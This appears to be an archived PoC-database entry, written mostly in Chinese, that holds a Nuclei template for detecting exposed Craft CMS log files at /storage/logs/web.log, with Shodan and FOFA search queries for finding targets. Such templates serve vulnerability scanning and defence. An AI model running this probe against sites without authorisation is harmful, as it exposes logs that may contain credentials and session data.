---
title: 'craftcms-log-disclosure: Craft CMS - Log File Disclosure'
cve: ''
severity: 中危
type: ''
vendor: craftcms
product: Craft CMS
published: '2026-01-27'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/craftcms-log-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/PsBVgQ5V1IpYIyXrO3M-TBJoP1SkBR9R_IPOzx2pXlp2ADMFZ4KslB4WBfnKdkZVedeTRho5hBOPFjo6dlJzjT1wri45Ppg
references:
- https://pentest-tools.com/vulnerabilities-exploits/craft-cms-log-file-disclosure_28729
- https://cve.imfht.com/poc_detail/a40b4fdc5daf4429e5a9311813d0cd306ccd11b6
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/debug/craftcms-debug-exposure.yaml
---

# craftcms-log-disclosure: Craft CMS - Log File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PsBVgQ5V1IpYIyXrO3M-TBJoP1SkBR9R_IPOzx2pXlp2ADMFZ4KslB4WBfnKdkZVedeTRho5hBOPFjo6dlJzjT1wri45Ppg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Craft CMS
- **收录日期**：2026-01-27
- **PoC 状态**：Public

## 描述

Detected exposed Craft CMS log files due to misconfiguration, allowing unauthenticated access to sensitive information including error messages, stack traces, database queries, and potentially credentials or session data.

## PoC

```yaml
id: craftcms-log-disclosure

info:
  name: Craft CMS - Log File Disclosure
  author: pussycat0x
  severity: medium
  description: |
    Detected exposed Craft CMS log files due to misconfiguration, allowing unauthenticated access to sensitive information including error messages, stack traces, database queries, and potentially credentials or session data.
  reference:
    - https://craftcms.com/docs/5.x/system/logging.html
    - https://craftcms.com/knowledge-base/locating-error-logs-and-database-backups
    - https://github.com/craftcms/cms/issues/3619
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.component:"Craft CMS"
    fofa-query: app="Craft-CMS"
  tags: craftcms,cms,exposure,logs,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/storage/logs/web.log"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "craft_cms"
          - "UrlManager"
          - "schemaVersion"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a004830460221009f5487223db414645376feff1565381b89f8abd0895abed0819130e11e03e120022100c1aa8774fe9c4ff40d079441ec90cefbd65651e6f81b01a0318b7d3771eede0b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_craftcms-log-disclosure-craft-cms-log-file-disclosure.yaml`](../../pocs/2026/2026_craftcms-log-disclosure-craft-cms-log-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/craftcms-log-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/craft-cms-log-file-disclosure_28729
- https://cve.imfht.com/poc_detail/a40b4fdc5daf4429e5a9311813d0cd306ccd11b6
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/debug/craftcms-debug-exposure.yaml
